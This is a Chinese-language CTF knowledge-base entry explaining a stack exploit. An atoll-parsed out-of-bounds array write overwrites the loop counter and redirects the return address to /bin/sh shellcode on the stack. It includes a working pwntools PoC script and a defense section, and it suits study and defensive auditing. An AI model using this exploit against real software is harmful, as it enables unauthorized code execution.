---
id: binary-pwn-stack-numeric-input-array-oob-loop-counter-stack-shellcode
title: 数字输入越界写栈数组：构造值的高位 dword 改写循环计数器跳到返回地址，返回地址填跳板执行栈上 shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: numeric-input-array-oob-loop-counter-overwrite-stack-shellcode
tags:
- pwn
- stack
- oob-write
- atoll
- loop-counter
- shellcode
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1221
  verified_at: '2026-12-14T06:02:58+08:00'
  notes: 已对照原文全文及27张图片核对；栈布局与0xc00000000改索引逻辑与原文exp一致
url: /docs/binary/pwn/stack/binary-pwn-stack-numeric-input-array-oob-loop-counter-stack-shellcode/
draft: false
kb_aliases:
- atoll 数字输入越界写
- 循环计数器覆盖
- v4[i] 越界写栈
- 数字写栈上 shellcode
- 高位 dword 改索引
---

## 一句话结论

循环把用户输入的数字（`atoll` 转 long long）写进栈数组且循环上限大于数组长度时，若循环计数器 `i` 恰好落在某个数组元素的高 4 字节内，发送一个高 dword 为目标索引的值即可改写 `i`，让后续写入直接落到返回地址与返回地址之上的栈区；返回地址填跳板（原文 0x40078d，`jmp rsp`/`call rsp` 一类），再按 8 字节一组把 shellcode 摆到跳板后的栈槽即可执行。

## 原理

- 典型 main：`__int64 v4[11]; int i;`，循环 `for (i=0; i<=19; ++i) v4[i] = readll();`，循环上限 19 超过数组长度 11，写越界。
- 栈布局：v4 在 `rbp-0x60`，`i` 在 `rbp-0x4`；`v4[11]` 覆盖 `rbp-0x8..rbp-0x1`，其高 4 字节正好是 `i` 的存储位置。
- 小端写入下，第 12 次（i=11）发送 `0x0000000C00000000`：低 dword 0 写到 rbp-0x8..rbp-0x5，高 dword 0x0C 写到 rbp-0x4..rbp-0x1，即 `i=12`；循环 `++i` 后 `i=13`，下一次写 `v4[13] = rbp+8`（返回地址）。
- 返回地址写入跳板地址（原文 0x40078d），函数返回后执行流跳到返回地址之上的 shellcode 起始（`v4[14]` 起，位于 rbp+0x10..），按 8 字节一组预先摆好。
- `readll` 用 `atoll(nptr)` 把十进制字符串转 long long：超过 `0x7fffffffffffffff` 的数值转换会溢出（原文实测返回 -1 一类异常值），因此每个 8 字节 shellcode 块按小端解释的值必须不超过 LLONG_MAX，即最高字节 < 0x80；用前置 NOP 调整首块（原文首块最高字节为 0x2f）并在末尾补 0 可满足。
- 写 `i` 的值同时决定低 dword：该次写入把 rbp-0x8 起的 4 字节写成 0，不影响后续布局。

## 触发条件

- 程序用 `atoll`/`atoi` 等把用户输入的数字写入栈数组，循环次数大于数组容量（越界写）。
- 循环计数器 `i` 与数组在栈上相邻（如 `v4[11]` 覆盖 `i`），或索引本身由可控变量决定。
- 返回地址之上存在可写栈空间用于放置 shellcode，且栈可执行（NX 关闭）或有可用跳板（原文栈可执行）。
- 输入以十进制字符串传输，数值受 long long 范围限制。

## 利用步骤

1. IDA 确认数组与 `i` 的栈偏移（如 v4 在 rbp-0x60、i 在 rbp-4），算出哪个元素覆盖 `i`。
2. 先正常填满数组元素，再发送 `目标索引 << 32` 改写 `i`（原文目标索引 12，使 ++i 后写入 v4[13]=返回地址）。
3. 下一次数字写返回地址为跳板地址（原文 0x40078d，需按二进制确认其指令语义）。
4. 之后每个数字写 8 字节 shellcode 块到返回地址之上的栈槽；用 NOP 调整保证每块数值最高字节 < 0x80。
5. 循环结束、函数返回，跳板跳到栈上 shellcode 执行。

## PoC

```python
from pwn import *
p = process("./target")
context.arch = 'amd64'

def send(n):
    p.sendline(str(n))
    sleep(0.1)

for _ in range(11):
    send(1)                 # 填满 v4[0..10]
send(0xc00000000)           # v4[11] 高 dword=0x0C -> i=12
send(0x40078d)              # ++i=13 -> 返回地址 = 跳板

shellcode = b"\x90\x90\x48\x31\xd2\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x48\xc1\xeb\x08\x53\x48\x89\xe7\x50\x57\x48\x89\xe6\xb0\x3b\x0f\x05"
shellcode = shellcode.ljust(0x30, b"\x00")
for i in range(6):
    send(u64(shellcode[8*i:8*i+8]))   # v4[14..19] = 返回地址之上
p.interactive()
```

## 变体与关联

- 变体：数组与 `i` 不相邻时，可寻找其他被越界写覆盖的循环边界变量/函数指针；若索引直接可控，可跳过计数器改写直接写返回地址。
- 变体：写值可控且 NX 开启时，可改为 8 字节一块的 ROP 链而非 shellcode。
- 关联：负数索引写返回地址见 [[binary-pwn-stack-negative-index-fgets-return-address-jmp-rax-shellcode]]；全局数组下标越界改密码/ROP 见 [[binary-pwn-stack-global-ticket-array-index5-overwrite-password-admin-rop]]。
- 边界：atoll 溢出行为依 libc 实现（原文实测负值），跳板语义需按目标确认；栈不可执行时需改走 ROP。

## 检测与防御

- 代码审计：数组循环上限必须等于数组容量；用户数字写入前做范围校验。
- 编译与测试：`-fsanitize=bounds`/ASan 可发现栈数组越界写；启用 NX 与栈保护提高利用门槛。
- 防御：对输入数值做上下界校验；不要把解析后的整数直接作为数组下标。
